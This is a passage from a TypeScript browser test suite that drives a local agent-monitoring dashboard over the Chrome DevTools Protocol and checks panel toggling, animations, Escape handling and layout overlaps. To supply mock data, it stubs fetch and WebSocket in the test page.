          'document.getElementById("tl-toggle-size")?.getAttribute("title") ?? ""',
        ),
        "Expand timeline",
      );

      // 3. Open For you via `#for-you-pill`, toggle closed cleanly via `#for-you-pill` (no double-toggle)
      await cdp.clickReal("#for-you-pill");
      await cdp.waitFor('document.querySelector("#triage-dock .triage-stack") !== null');
      await cdp.clickReal("#for-you-pill");
      await cdp.waitFor('document.querySelector("#triage-dock .triage-stack") === null');

      // 4. Re-open, type a reply draft, click empty canvas -> panel collapses; re-open -> draft preserved!
      await cdp.clickReal("#for-you-pill");
      await cdp.waitFor(
        'document.querySelector("#triage-dock .triage-stack") !== null && document.querySelector("#for-you-sec .fy-card button.fy-reply-btn") !== null',
      );
      await cdp.click("#for-you-sec .fy-card button.fy-reply-btn");
      await cdp.waitFor(
        'document.querySelector("#for-you-sec textarea.fy-compose-input") !== null',
      );
      await cdp.eval(`(() => {
        const ta = document.querySelector("#for-you-sec textarea.fy-compose-input");
        ta.value = "Draft kept across outside click";
        ta.dispatchEvent(new Event("input", { bubbles: true }));
      })()`);

      // Click empty board canvas area on the right side (clear of cards and `#triage-dock`)
      const blankPt = await cdp.eval<{ x: number; y: number }>(`(() => {
        const vp = document.getElementById("territory-viewport").getBoundingClientRect();
        return { x: Math.round(vp.right - 24), y: Math.round(vp.top + 140) };
      })()`);
      await cdp.send("Input.dispatchMouseEvent", { type: "mouseMoved", ...blankPt });
      await cdp.send("Input.dispatchMouseEvent", {
        type: "mousePressed",
        ...blankPt,
        button: "left",
        clickCount: 1,
      });
      await cdp.send("Input.dispatchMouseEvent", {
        type: "mouseReleased",
        ...blankPt,
        button: "left",
        clickCount: 1,
      });
      await cdp.waitFor('document.querySelector("#triage-dock .triage-stack") === null');

      await cdp.clickReal("#for-you-pill");
      await cdp.waitFor(
        'document.querySelector("#for-you-sec textarea.fy-compose-input") !== null',
      );
      assert.equal(
        await cdp.eval<string>(
          'document.querySelector("#for-you-sec textarea.fy-compose-input")?.value ?? ""',
        ),
        "Draft kept across outside click",
      );

      // 5. Opening a secondary proposal modal from Needs you and clicking its backdrop keeps `.triage-stack` open underneath
      const hasProposalBtn = await cdp.eval<boolean>(
        'document.querySelector("#triage-dock .tr-gov-card button") !== null',
      );
      if (hasProposalBtn) {
        await cdp.click("#triage-dock .tr-gov-card button");
        await cdp.waitFor('!document.getElementById("proposal-sheet").hidden');
        await cdp.clickReal("#proposal-backdrop");
        await cdp.waitFor('document.getElementById("proposal-sheet").hidden');
        assert.equal(
          await cdp.eval<boolean>('document.querySelector("#triage-dock .triage-stack") !== null'),
          true,
          "dismissing secondary proposal modal must keep For you / Needs you open underneath",
        );
      }

      // 6. Pressing Escape collapses `.triage-stack`
      await cdp.eval(
        'window.dispatchEvent(new KeyboardEvent("keydown", { key: "Escape", bubbles: true }))',
      );
      await cdp.waitFor('document.querySelector("#triage-dock .triage-stack") === null');

      // 7. Clicking a topbar popover (`#notify-toggle-btn`) while For you is open closes `.triage-stack` (mutual exclusion)
      await cdp.clickReal("#for-you-pill");
      await cdp.waitFor('document.querySelector("#triage-dock .triage-stack") !== null');
      await cdp.clickReal("#notify-toggle-btn");
      await cdp.waitFor(
        '!document.getElementById("notify-popover").hidden && document.querySelector("#triage-dock .triage-stack") === null',
      );

      assert.deepEqual(cdp.pageErrors, [], `Page errors: ${cdp.pageErrors.join("; ")}`);
      assert.deepEqual(cdp.consoleErrors, [], `Console errors: ${cdp.consoleErrors.join("; ")}`);
    } finally {
      await closePage(cdp, targetId);
    }
  });

  it("plays center-outward unfold and fold animations on For you, New seat, command palette, and popovers", async () => {
    const { cdp, targetId } = await openPage(`http://127.0.0.1:${demoPort}/`);
    try {
      await cdp.waitFor(
        'document.getElementById("status")?.classList.contains("on") && document.getElementById("new-seat-btn") !== null && !document.getElementById("for-you-pill").hidden',
      );
      await cdp.eval(`(() => {
        if (document.querySelector("#triage-dock .triage-stack") !== null) {
          document.querySelector("#triage-dock .triage-pill").click();
        }
      })()`);
      await cdp.waitFor('document.querySelector("#triage-dock .triage-stack") === null');

      // Record real Chromium transitionstart / animationstart events across all target surfaces.
      await cdp.eval(`(() => {
        window.__motionLog = [];
        document.addEventListener("animationstart", (e) => {
          const el = e.target;
          if (!(el instanceof HTMLElement)) return;
          window.__motionLog.push({
            kind: "anim",
            id: el.id || el.className.split(" ")[0] || "",
            name: e.animationName,
          });
        }, true);
        document.addEventListener("transitionstart", (e) => {
          const el = e.target;
          if (!(el instanceof HTMLElement)) return;
          window.__motionLog.push({
            kind: "trans",
            id: el.id || el.className.split(" ")[0] || "",
            prop: e.propertyName,
          });
        }, true);
      })()`);

      // 1. For you / Needs you unfolds horizontally from top-center and folds closed on outside click.
      await cdp.clickReal("#for-you-pill");
      await cdp.waitFor('document.querySelector("#triage-dock .triage-stack") !== null');
      await cdp.waitFor(
        '(() => { const s = document.querySelector("#triage-dock .triage-stack"); return s !== null && s.getAnimations().every((a) => a.playState !== "running"); })()',
      );
      const triageCheck = await cdp.eval<{
        hasReveal: boolean;
        originCentered: boolean;
        opacity: string;
      }>(`(() => {
        const s = document.querySelector("#triage-dock .triage-stack");
        const cs = getComputedStyle(s);
        const [ox] = cs.transformOrigin.split(" ").map((v) => Number.parseFloat(v));
        const r = s.getBoundingClientRect();
        return {
          hasReveal: window.__motionLog.some((m) => m.kind === "anim" && m.name === "stackReveal"),
          originCentered: Math.abs(ox - r.width / 2) <= 2,
          opacity: cs.opacity,
        };
      })()`);
      assert.equal(
        triageCheck.hasReveal,
        true,
        `Expected stackReveal animation: ${JSON.stringify(triageCheck)}`,
      );
      assert.equal(
        triageCheck.originCentered,
        true,
        `Expected centered transform-origin on .triage-stack: ${JSON.stringify(triageCheck)}`,
      );
      assert.equal(triageCheck.opacity, "1");

      await cdp.clickReal("#for-you-pill");
      await cdp.waitFor('document.querySelector("#triage-dock .triage-stack") === null');
      const triageClosed = await cdp.eval<boolean>(
        'window.__motionLog.some((m) => m.kind === "anim" && m.name === "stackCollapse")',
      );
      assert.equal(triageClosed, true, "Expected stackCollapse close animation on .triage-stack");

      // 2. New seat sheet runs real CSS transitions on open (proving layout flush before rAF works) and on close.
      await cdp.eval("window.__motionLog = []");
      await cdp.clickReal("#new-seat-btn");
      await cdp.waitFor(
        '!document.getElementById("seat-form-sheet").hidden && document.getElementById("seat-form-sheet").classList.contains("is-open") && document.getElementById("sf-cancel-btn") !== null',
      );
      await cdp.waitFor(
        'document.getElementById("seat-form-sheet").getAnimations().every((a) => a.playState !== "running")',
      );
      const seatFormOpen = await cdp.eval<{
        hadTransform: boolean;
        hadOpacity: boolean;
        originCentered: boolean;
        opacity: string;
      }>(`(() => {
        const s = document.getElementById("seat-form-sheet");
        const cs = getComputedStyle(s);
        const [ox, oy] = cs.transformOrigin.split(" ").map((v) => Number.parseFloat(v));
        const r = s.getBoundingClientRect();
        return {
          hadTransform: window.__motionLog.some((m) => m.kind === "trans" && m.id === "seat-form-sheet" && m.prop === "transform"),
          hadOpacity: window.__motionLog.some((m) => m.kind === "trans" && m.id === "seat-form-sheet" && m.prop === "opacity"),
          originCentered: Math.abs(ox - r.width / 2) <= 2 && Math.abs(oy - r.height / 2) <= 2,
          opacity: cs.opacity,
        };
      })()`);
      assert.equal(
        seatFormOpen.hadTransform,
        true,
        `Expected real transform transition opening New seat: ${JSON.stringify(seatFormOpen)}`,
      );
      assert.equal(
        seatFormOpen.hadOpacity,
        true,
        `Expected real opacity transition opening New seat: ${JSON.stringify(seatFormOpen)}`,
      );
      assert.equal(
        seatFormOpen.originCentered,
        true,
        `Expected centered transform-origin on New seat: ${JSON.stringify(seatFormOpen)}`,
      );
      assert.equal(seatFormOpen.opacity, "1");

      await cdp.eval("window.__motionLog = []");
      await cdp.clickReal("#sf-cancel-btn");
      await cdp.waitFor('document.getElementById("seat-form-sheet").hidden');
      const seatFormClose = await cdp.eval<{ hadTransform: boolean; childCount: number }>(`({
        hadTransform: window.__motionLog.some((m) => m.kind === "trans" && m.id === "seat-form-sheet" && m.prop === "transform"),
        childCount: document.getElementById("seat-form-sheet").children.length,
      })`);
      assert.equal(
        seatFormClose.hadTransform,
        true,
        `Expected smooth reverse transform transition closing New seat: ${JSON.stringify(seatFormClose)}`,
      );
      assert.equal(
        seatFormClose.childCount,
        0,
        "Expected New seat DOM to clear after close transition finishes",
      );

      // 3. Command palette and History popover run real center-outward open animations.
      await cdp.eval("window.__motionLog = []");
      await cdp.clickReal("#quick-dispatch-btn");
      await cdp.waitFor(
        '!document.getElementById("cmd-palette").hidden && document.getElementById("cmd-palette").classList.contains("is-open")',
      );
      await cdp.waitFor(
        'document.getElementById("cmd-palette").getAnimations().every((a) => a.playState !== "running")',
      );
      const palOpen = await cdp.eval<boolean>(
        'window.__motionLog.some((m) => m.kind === "trans" && m.id === "cmd-palette" && m.prop === "transform")',
      );
      assert.equal(palOpen, true, "Expected real transform transition opening command palette");
      await cdp.clickReal("#pal-close-btn");
      await cdp.waitFor('document.getElementById("cmd-palette").hidden');

      await cdp.eval("window.__motionLog = []");
      await cdp.clickReal("#history-toggle-btn");
      await cdp.waitFor(
        '!document.getElementById("history-popover").hidden && window.__motionLog.some((m) => m.kind === "anim" && m.id === "history-popover" && m.name === "popReveal")',
      );
      await cdp.waitFor(
        'document.getElementById("history-popover").getAnimations().every((a) => a.playState !== "running")',
      );
      const histOpen = await cdp.eval<{ hasReveal: boolean; originCentered: boolean }>(`(() => {
        const p = document.getElementById("history-popover");
        const cs = getComputedStyle(p);
        const [ox] = cs.transformOrigin.split(" ").map((v) => Number.parseFloat(v));
        const r = p.getBoundingClientRect();
        return {
          hasReveal: window.__motionLog.some(
            (m) => m.kind === "anim" && m.id === "history-popover" && m.name === "popReveal",
          ),
          originCentered: Math.abs(ox - r.width / 2) <= 2,
        };
      })()`);
      assert.equal(histOpen.hasReveal, true, "Expected popReveal animation on history popover");
      assert.equal(
        histOpen.originCentered,
        true,
        `Expected centered transform-origin on history popover: ${JSON.stringify(histOpen)}`,
      );

      assert.deepEqual(cdp.pageErrors, [], `Page errors: ${cdp.pageErrors.join("; ")}`);
      assert.deepEqual(cdp.consoleErrors, [], `Console errors: ${cdp.consoleErrors.join("; ")}`);
    } finally {
      await closePage(cdp, targetId);
    }
  });

  it("keeps stacked ending_lines banners clear of YOU/Sources, avoids CJK title and reply_blocked card overlaps, and keeps 9-line overview exclamation glyphs >= 3x9px", async () => {
    const { cdp, targetId } = await openPage("about:blank");
    try {
      await cdp.send("Page.addScriptToEvaluateOnNewDocument", {
        source: `(() => {
          const extraLines = ["ops-east", "ops-west", "qa-bench", "release-lab"];
          const RealFetch = window.fetch.bind(window);
          window.fetch = async (input, init) => {
            if (window.__enableNineLines && typeof init?.body === "string") {
              try {
                const req = JSON.parse(init.body);
                if (req.op === "line.list") {
                  const res = await RealFetch(input, init);
                  const json = await res.json();
                  if (json.ok && Array.isArray(json.result)) {
                    const more = extraLines.map((ln, idx) => ({
                      line: ln,
                      current: false,
                      title: idx % 2 === 0 ? "Cluster " + (idx + 1) : null,
                      about: null,
                    }));
                    return new Response(
                      JSON.stringify({ ok: true, result: [...json.result, ...more] }),
                      { status: 200, headers: { "content-type": "application/json" } },
                    );
                  }
                }
                if (extraLines.includes(req.line)) {
                  if (req.op === "status.get") {
                    const idx = extraLines.indexOf(req.line);
                    return new Response(
                      JSON.stringify({
                        ok: true,
                        result: [
                          {
                            seat: "lead",
                            state: "working",
                            host: "claude-code",
                            account_label: "claude-work",
                            device_name: idx % 2 === 0 ? "mac-studio" : "linux-box",
                            instance: "1.0",
                          },
                          {
                            seat: "gate",
                            state: "blocked",
                            waiting_for: "Approve migration",
                            attention: { kind: "permission" },
                            host: "codex",
                            account_label: "codex-pro",
                            device_name: idx % 2 === 0 ? "mac-studio" : "linux-box",
                            instance: "1.1",
                          },
                          {
                            seat: "worker",
                            state: "idle",
                            host: "antigravity",
                            device_name: "thinkpad-dev",
                            instance: "1.2",
                          },
                        ],
                      }),
                      { status: 200, headers: { "content-type": "application/json" } },
                    );
                  }
                  if (req.op === "rules.show") {
                    return new Response(
                      JSON.stringify({
                        ok: true,
                        result: { rules: { star: { hub: "lead" } }, role: "owner" },
                      }),
                      { status: 200, headers: { "content-type": "application/json" } },
                    );
                  }
                  if (req.op === "log.query") {
                    return new Response(
                      JSON.stringify({ ok: true, result: { events: [], next: null } }),
                      { status: 200, headers: { "content-type": "application/json" } },
                    );
                  }
                }
              } catch {}
            }
            return RealFetch(input, init);
          };

          const RealWS = window.WebSocket;
          window.WebSocket = class extends RealWS {
            send(frame) {
              try {
                const m = JSON.parse(frame);
                if (m.follow === "local.follow") ${LOCAL_FOLLOWED}
                if (m.follow === "board.follow") ${BOARD_FOLLOWED}
              } catch {}
              super.send(frame);
            }
          };
          window.__pushLocal = (status) =>
            window.__local.ws.dispatchEvent(
              new MessageEvent("message", {
                data: JSON.stringify({ type: "event", id: window.__local.id, event: { status } }),
              }),
            );
          window.__pushBoard = (event) =>
            window.__board.ws.dispatchEvent(
              new MessageEvent("message", {
                data: JSON.stringify({ type: "event", id: window.__board.id, event }),
              }),
            );
        })();`,
      });

      await cdp.send("Page.navigate", { url: `http://127.0.0.1:${demoPort}/` });
      await cdp.waitFor(
        'document.getElementById("status")?.classList.contains("on") && window.__local?.given === true && window.__board?.syncedLines?.["team-line"] === true && (document.getElementById("line-select")?.options.length ?? 0) > 0',
      );
      await cdp.chooseLine("team-line");
      await cdp.waitFor(
        "document.querySelector('#territory-graph .t-operator') !== null && document.querySelector('#territory-graph .t-src') !== null && document.querySelector('#territory-graph [data-seat=\"api\"]') !== null",
      );

      // Collapse triage stack if expanded so we inspect the resting board HUD + stacked top banners
      await cdp.eval(`(() => {
        if (document.querySelector("#triage-dock .triage-stack") !== null) {
          document.querySelector("#triage-dock .triage-pill").click();
        }
      })()`);

      // 1. Push 4 stacked ending_lines banners (2 shown + 1 folded <details>, then expand <details>)
      //    and verify neither #ending-lines nor top HUD bars cover YOU or Sources.
      const nowMs = Date.now();
      const fourEnding = ["alpha-old", "beta-old", "gamma-old", "delta-old"].map((ln, idx) => ({
        line: ln,
        by: "studio-box",
        at: nowMs / 1000,
        learned_at: nowMs,
        clears_at: nowMs + (idx + 1) * 3_600_000,
      }));
      await cdp.eval(`window.__pushLocal(${JSON.stringify({ ending_lines: fourEnding })})`);
      await cdp.waitFor(
        '!document.getElementById("ending-lines").hidden && document.querySelector("#ending-lines details > summary") !== null',
      );

      const checkTopClearance = async (label: string) => {
        await cdp.waitFor(`(() => {
          const endEl = document.getElementById("ending-lines");
          const stage = document.getElementById("canvas-stage");
          const op = document.querySelector("#territory-graph .t-operator");
          const src = document.querySelector("#territory-graph .t-src");
          if (!endEl || !stage || !op || !src) return false;
          const er = endEl.getBoundingClientRect();
          const sr = stage.getBoundingClientRect();
          const obr = op.getBoundingClientRect();
          const sbr = src.getBoundingClientRect();
          if (er.bottom > sr.top + 1) return false;
          if (obr.top < er.bottom + 4 || sbr.top < er.bottom + 4) return false;
          const opHit = document.elementFromPoint((obr.left + obr.right) / 2, (obr.top + obr.bottom) / 2);
          const srcHit = document.elementFromPoint((sbr.left + sbr.right) / 2, (sbr.top + sbr.bottom) / 2);
          return opHit !== null && op.contains(opHit) && srcHit !== null && src.contains(srcHit);
        })()`);
        const snap = await cdp.eval<{
          endingBottom: number;
          stageTop: number;
          opTop: number;
          srcTop: number;
        }>(`(() => {
          const er = document.getElementById("ending-lines").getBoundingClientRect();
          const sr = document.getElementById("canvas-stage").getBoundingClientRect();
          const obr = document.querySelector("#territory-graph .t-operator").getBoundingClientRect();
          const sbr = document.querySelector("#territory-graph .t-src").getBoundingClientRect();
          return { endingBottom: er.bottom, stageTop: sr.top, opTop: obr.top, srcTop: sbr.top };
        })()`);
        assert.ok(
          snap.endingBottom <= snap.stageTop + 1 &&
            snap.opTop >= snap.endingBottom + 4 &&
            snap.srcTop >= snap.endingBottom + 4,
          `${label}: ending_lines must stay clear of canvas stage, YOU, and Sources (${JSON.stringify(snap)})`,
        );
      };

      await checkTopClearance("folded 4 ending_lines");
      await cdp.click("#ending-lines details > summary");
      await checkTopClearance("expanded 4 ending_lines");
      await cdp.eval("window.__pushLocal({ ending_lines: [] })");
      await cdp.waitFor('document.getElementById("ending-lines").hidden');

      // 2 & 3. Push wide CJK seat.describe titles + reply_blocked variants (with and without context %)
      //        onto team-line seats and verify zero bounding-box overlaps inside the rendered cards.
      await cdp.eval(`(() => {
        window.__pushBoard({
          type: "status",
          line: "team-line",
          status: {
            seat: "pm",
            state: "working",
            host: "claude-code",
            user: "alice",
            instance: "1.0",
            title: "\\u753b\\u5e03\\u7269\\u7406\\u4e0e\\u672c\\u673a\\u5de5\\u4f5c\\u53f0\\u603b\\u63a7\\u8c03\\u5ea6\\u4e2d\\u5fc3",
            title_by: "person",
            signals: {
              context: { state: "known", used_percent: 78 },
              activity: { last_tool: "apply_patch" },
            },
          },
        });
        window.__pushBoard({
          type: "status",
          line: "team-line",
          status: {
            seat: "api",
            state: "working",
            host: "codex",
            user: "alice",
            device_name: "mac-studio",
            instance: "2.1",
            title: "\\u753b\\u5e03\\u7269\\u7406\\u4e0e\\u672c\\u673a\\u5de5\\u4f5c\\u53f0",
            title_by: "person",
            reply_blocked: "collaborators",
            signals: {
              context: { state: "known", used_percent: 84 },
              activity: { last_tool: "apply_patch" },
            },
          },
        });
        window.__pushBoard({
          type: "status",
          line: "team-line",
          status: {
            seat: "spec",
            state: "idle",
            host: "codex",
            user: "alice",
            instance: "1.2",
            title: "\\u793e\\u533a\\u8fd0\\u8425\\u4e0e\\u591a\\u8bed\\u8a00\\u8d28\\u68c0\\u5de5\\u4f5c\\u53f0",
            title_by: "person",
            reply_blocked: "declared",
          },
        });
      })()`);

      await cdp.waitFor(
        '(document.querySelector(\'#territory-graph [data-seat="spec"]\')?.getAttribute("data-reply-blocked") ?? "") === "declared"',
      );

      const cardIssues = await cdp.eval<string[]>(`(() => {
        const overlaps = (a, b, pad = 0.5) =>
          a.width > 0 && a.height > 0 && b.width > 0 && b.height > 0 &&
          a.left < b.right - pad && a.right > b.left + pad &&
          a.top < b.bottom - pad && a.bottom > b.top + pad;
        const issues = [];
        for (const seat of ["pm", "api", "spec"]) {
          const card = document.querySelector('#territory-graph [data-seat="' + seat + '"]');
          if (!card) {
            issues.push(seat + ": missing card");
            continue;
          }
          const nameEl = card.querySelector(".t-node-name");
          const hostIc = card.querySelector(".t-node-ic");
          const starIc = card.querySelector(".t-primary-star");
          if (!nameEl || !hostIc) {
            issues.push(seat + ": missing title or host icon");
            continue;
          }
          const nr = nameEl.getBoundingClientRect();
          const ir = hostIc.getBoundingClientRect();
          if (nr.right > ir.left - 2) {
            issues.push(seat + ": CJK title overlaps/crowds host icon (title.right=" + nr.right.toFixed(1) + ", icon.left=" + ir.left.toFixed(1) + ")");
          }
          if (starIc) {
            const sr = starIc.getBoundingClientRect();
            if (nr.right > sr.left - 2) {
              issues.push(seat + ": CJK title overlaps primary star (title.right=" + nr.right.toFixed(1) + ", star.left=" + sr.left.toFixed(1) + ")");
            }
          }

          const parts = [];
          for (const txt of card.querySelectorAll(":scope > text")) {
            parts.push({ label: "text(" + (txt.textContent ?? "").trim() + ")", r: txt.getBoundingClientRect() });
          }
          const pillRect = card.querySelector(".t-reply-pill rect");
          if (pillRect) {
            parts.push({ label: "reply-pill", r: pillRect.getBoundingClientRect() });
          }
          for (let i = 0; i < parts.length; i++) {
            for (let j = i + 1; j < parts.length; j++) {
              if (overlaps(parts[i].r, parts[j].r, 0.5)) {
                issues.push(seat + ": " + parts[i].label + " overlaps " + parts[j].label);
              }
            }
          }
        }
        return issues;
      })()`);
      assert.deepEqual(cardIssues, [], `Seat card overlap issues: ${cardIssues.join("; ")}`);

      // 4. Enable 9 lines with blocked seats & shared resources, switch to All-Lines Overview,
      //    and verify every exclamation glyph renders >= 3.4px wide and >= 9.5px tall.
      await cdp.eval(`(() => {
        window.__enableNineLines = true;
        window.__pushBoard({ type: "lines" });
      })()`);
      await cdp.waitFor('(document.getElementById("line-select")?.options.length ?? 0) >= 9');
      await cdp.click("#overview-toggle-btn");
      await cdp.waitFor(
        '!document.getElementById("constellation-view").hidden && document.querySelectorAll("#cosmos-stage [data-const-line]").length >= 9',
      );

      const nineLineCheck = await cdp.eval<{
        islandCount: number;
        exclamationCount: number;
        issues: string[];
      }>(`(() => {
        const svg = document.querySelector("#cosmos-stage svg");
        const islands = svg ? svg.querySelectorAll("[data-const-line]") : [];
        const exEls = svg ? svg.querySelectorAll('[data-seat-shape="exclamation"]') : [];
        const issues = [];
        for (const ex of exEls) {
          const r = ex.getBoundingClientRect();
          if (r.width < 3.2 || r.height < 9.2) {
            const ln = ex.closest("[data-const-line]")?.getAttribute("data-const-line") ?? "?";
            issues.push(ln + ": exclamation too small (" + r.width.toFixed(1) + "x" + r.height.toFixed(1) + "px)");
          }
          if (ex.querySelectorAll("circle").length > 0) {
            issues.push("exclamation contains forbidden <circle>");
          }
        }
        return { islandCount: islands.length, exclamationCount: exEls.length, issues };
      })()`);
      assert.ok(
        nineLineCheck.islandCount >= 9,
        `expected >= 9 lines, got ${nineLineCheck.islandCount}`,
      );
      assert.ok(
        nineLineCheck.exclamationCount >= 5,
        `expected >= 5 blocked exclamation badges across 9 lines, got ${nineLineCheck.exclamationCount}`,
      );
      assert.deepEqual(
        nineLineCheck.issues,
        [],
        `9-line overview exclamation issues: ${nineLineCheck.issues.join("; ")}`,
      );

      assert.deepEqual(cdp.pageErrors, []);
      assert.deepEqual(cdp.consoleErrors, []);
    } finally {
      await closePage(cdp, targetId);
    }
  });

  it("line menu and avatar customizer open visibly, close first on Escape, and clear with palette", async () => {
    const { cdp, targetId } = await openPage(`http://127.0.0.1:${demoPort}/`);
    try {
      await cdp.send("Emulation.setDeviceMetricsOverride", {
        width: 1280,
        height: 860,
        deviceScaleFactor: 1,
        mobile: false,
      });
      await cdp.waitFor(
        'document.getElementById("status")?.classList.contains("on") && (document.getElementById("line-select")?.options.length ?? 0) > 0',
      );
      await cdp.chooseLine("my-fleet");
      await cdp.waitFor('document.querySelector("#territory-graph .t-avatar-slot") !== null');

      // 1. Header line picker menu opens opaque (opacity === 1) and closes cleanly on Escape
      await cdp.click("#line-picker-btn");
      await cdp.waitFor(
        '(() => { const m = document.getElementById("ui-menu"); return m !== null && !m.hidden && m.classList.contains("is-visible") && Number.parseFloat(getComputedStyle(m).opacity) >= 0.99; })()',
      );
      const headerMenu = await cdp.eval<{
        opacity: number;
        triggerOpen: boolean;
        selectedCount: number;
      }>(`(() => {
        const m = document.getElementById("ui-menu");
        const btn = document.getElementById("line-picker-btn");
        return {
          opacity: Number.parseFloat(getComputedStyle(m).opacity),
          triggerOpen: btn.classList.contains("is-open"),
          selectedCount: m.querySelectorAll(".ui-menu-item.is-selected").length,
        };
      })()`);
      assert.ok(headerMenu.opacity >= 0.99, JSON.stringify(headerMenu));
      assert.equal(headerMenu.triggerOpen, true);
      assert.equal(headerMenu.selectedCount, 1);

      await cdp.send("Input.dispatchKeyEvent", {
        type: "keyDown",
        key: "Escape",
        code: "Escape",
        windowsVirtualKeyCode: 27,
      });
      await cdp.send("Input.dispatchKeyEvent", {
        type: "keyUp",
        key: "Escape",
        code: "Escape",
        windowsVirtualKeyCode: 27,
      });
      await cdp.waitFor(
        'document.getElementById("ui-menu").hidden && !document.getElementById("ui-menu").classList.contains("is-visible") && !document.getElementById("line-picker-btn").classList.contains("is-open")',
      );

      // 2. Palette line picker opens opaque above #cmd-palette; first Escape closes menu only; closing palette closes menu
      await cdp.click("#quick-dispatch-btn");
      await cdp.waitFor(
        '!document.getElementById("cmd-palette").hidden && document.getElementById("cmd-palette").classList.contains("is-open")',
      );
      await cdp.click("#pal-line-btn");
      await cdp.waitFor(
        '(() => { const m = document.getElementById("ui-menu"); return m !== null && !m.hidden && m.classList.contains("is-visible") && Number.parseFloat(getComputedStyle(m).opacity) >= 0.99; })()',
      );
      const palMenu = await cdp.eval<{
        opacity: number;
        triggerOpen: boolean;
        menuZ: number;
        palZ: number;
      }>(`(() => {
        const m = document.getElementById("ui-menu");
        const p = document.getElementById("cmd-palette");
        return {
          opacity: Number.parseFloat(getComputedStyle(m).opacity),
          triggerOpen: document.getElementById("pal-line-btn").classList.contains("is-open"),
          menuZ: Number.parseInt(getComputedStyle(m).zIndex || "0", 10),
          palZ: Number.parseInt(getComputedStyle(p).zIndex || "0", 10),
        };
      })()`);
      assert.ok(palMenu.opacity >= 0.99, JSON.stringify(palMenu));
      assert.equal(palMenu.triggerOpen, true);
      assert.ok(palMenu.menuZ > palMenu.palZ, JSON.stringify(palMenu));

      await cdp.send("Input.dispatchKeyEvent", {
        type: "keyDown",
        key: "Escape",
        code: "Escape",
        windowsVirtualKeyCode: 27,
      });
      await cdp.send("Input.dispatchKeyEvent", {
        type: "keyUp",
        key: "Escape",
        code: "Escape",
        windowsVirtualKeyCode: 27,
      });
      await cdp.waitFor(
        'document.getElementById("ui-menu").hidden && !document.getElementById("pal-line-btn").classList.contains("is-open")',
      );
      assert.equal(
        await cdp.eval<boolean>(
          '!document.getElementById("cmd-palette").hidden && document.getElementById("cmd-palette").classList.contains("is-open")',
        ),
        true,
        "first Escape must close #ui-menu without closing #cmd-palette",
      );

      // Reopen menu inside palette, then close palette via close button -> menu closes too
      await cdp.click("#pal-line-btn");
      await cdp.waitFor(
        '(() => { const m = document.getElementById("ui-menu"); return m !== null && !m.hidden && Number.parseFloat(getComputedStyle(m).opacity) >= 0.99; })()',
      );
      await cdp.click("#pal-close-btn");
      await cdp.waitFor(
        'document.getElementById("cmd-palette").hidden && document.getElementById("ui-menu").hidden && !document.getElementById("pal-line-btn").classList.contains("is-open")',
      );

      // 3. Seat avatar popover opens opaque with styled swatches/chips and closes cleanly on Escape
      await cdp.click("#territory-graph .t-avatar-slot");
      await cdp.waitFor(
        '(() => { const p = document.getElementById("avatar-popover"); return p !== null && !p.hidden && p.classList.contains("is-visible") && Number.parseFloat(getComputedStyle(p).opacity) >= 0.99; })()',
      );
      const avatarState = await cdp.eval<{
        opacity: number;
        triggerOpen: boolean;
        skinCount: number;
        skinWidth: number;
        chipCount: number;
      }>(`(() => {
        const p = document.getElementById("avatar-popover");
        const firstSkin = p.querySelector(".avp-skin");
        const sr = firstSkin ? firstSkin.getBoundingClientRect() : { width: 0 };
        return {
          opacity: Number.parseFloat(getComputedStyle(p).opacity),
          triggerOpen: document.querySelector("#territory-graph .t-avatar-slot")?.classList.contains("is-open") === true,
          skinCount: p.querySelectorAll(".avp-skin").length,
          skinWidth: Math.round(sr.width),
          chipCount: p.querySelectorAll(".avp-chip").length,
        };
      })()`);
      assert.ok(avatarState.opacity >= 0.99, JSON.stringify(avatarState));
      assert.equal(avatarState.triggerOpen, true);
      assert.ok(avatarState.skinCount >= 10, JSON.stringify(avatarState));
      assert.ok(
        avatarState.skinWidth >= 16,
        `avatar skin swatches must have visible size: ${JSON.stringify(avatarState)}`,
      );
      assert.ok(avatarState.chipCount >= 10, JSON.stringify(avatarState));

      // Picking a color updates active swatch; Reset restores defaults
      await cdp.click("#avatar-popover .avp-skin:not(.is-on)");
      await cdp.click("#avatar-popover .avp-reset");

      await cdp.send("Input.dispatchKeyEvent", {
        type: "keyDown",
        key: "Escape",
        code: "Escape",
        windowsVirtualKeyCode: 27,
      });
      await cdp.send("Input.dispatchKeyEvent", {
        type: "keyUp",
        key: "Escape",
        code: "Escape",
        windowsVirtualKeyCode: 27,
      });
      await cdp.waitFor(
        'document.getElementById("avatar-popover").hidden && !document.getElementById("avatar-popover").classList.contains("is-visible") && document.querySelector("#territory-graph .t-avatar-slot.is-open") === null',
      );

      assert.deepEqual(cdp.pageErrors, []);
      assert.deepEqual(cdp.consoleErrors, []);
    } finally {
      await closePage(cdp, targetId);
    }
  });

  // Fails if making the timeline taller covers the top of the board ("YOU") under the bar of
  // buttons in an 813 px window, or if resizing the timeline resets a board the person moved or
  // zoomed themselves (#739).
  it("the board is fitted again when the timeline changes height, unless moved or zoomed (#739)", async () => {
    const { cdp, targetId } = await openPage(`http://127.0.0.1:${demoPort}/`);
    try {
      await cdp.send("Emulation.setDeviceMetricsOverride", {
        width: 1280,
        height: 813,
        deviceScaleFactor: 1,
        mobile: false,
      });
      await cdp.waitFor(
        'window.innerHeight === 813 && document.getElementById("status")?.classList.contains("on") && (document.getElementById("line-select")?.options.length ?? 0) > 0',
      );
      await cdp.chooseLine("my-fleet");
      await cdp.waitFor(
        'document.querySelectorAll("#territory-graph .t-node").length >= 3 && document.getElementById("timeline-dock") !== null',
      );

      const waitTimelineSettled = async (expanded: boolean) => {
        await cdp.waitFor(
          `(() => {
            const dock = document.getElementById("timeline-dock");
            const btn = document.getElementById("tl-toggle-tall");
            if (!dock || !btn) return false;
            if (dock.classList.contains("is-expanded") !== ${expanded}) return false;
            const b = btn.getBoundingClientRect();
            if (b.width <= 0 || b.height <= 0) return false;
            const hit = document.elementFromPoint((b.left + b.right) / 2, (b.top + b.bottom) / 2);
            return hit !== null && (hit === btn || btn.contains(hit));
          })()`,
        );
        const snap = () =>
          cdp.eval<{ top: number; height: number; transform: string }>(`(() => {
            const dock = document.getElementById("timeline-dock");
            const btn = document.getElementById("tl-toggle-tall");
            const world = document.getElementById("territory-world");
            return {
              top: Math.round((btn?.getBoundingClientRect().top ?? 0) * 10),
              height: Math.round((dock?.getBoundingClientRect().height ?? 0) * 10),
              transform: world?.style.transform ?? "",
            };
          })()`);
        let prev = await snap();
        let stableCount = 0;
        for (let i = 0; i < 30 && stableCount < 2; i += 1) {
          await new Promise((r) => setTimeout(r, 80));
          const cur = await snap();
          if (
            cur.top === prev.top &&
            cur.height === prev.height &&
